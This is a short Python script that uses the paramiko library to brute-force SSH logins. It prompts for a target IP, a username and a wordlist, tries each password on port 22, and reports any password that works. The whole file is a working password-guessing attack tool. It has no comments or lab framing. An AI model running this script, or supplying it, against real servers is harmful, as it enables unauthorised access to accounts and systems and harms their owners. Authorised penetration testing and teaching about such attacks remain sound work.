import paramiko
import sys
import os

target = str(input("Enter the target ip: "))
username = str(input("Enter the username to bruteforce: "))
password_file = str(input("Enter the path to wordlist: "))

def ssh_connect(password, code=0):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        ssh.connect(target, port=22, username=username, password=password)
    except paramiko.AuthenticationException:
        code = 1
    ssh.close()
    return code

with open(password_file,'r') as file:
    for line in file:
        password = line.strip()

        try:
            response = ssh_connect(password)

            if response == 0:
                print(f"Found password: {password}")
                exit(0)
            elif response == 1:
                print("No luck")
        except Exception as e:
            print(e)
        pass

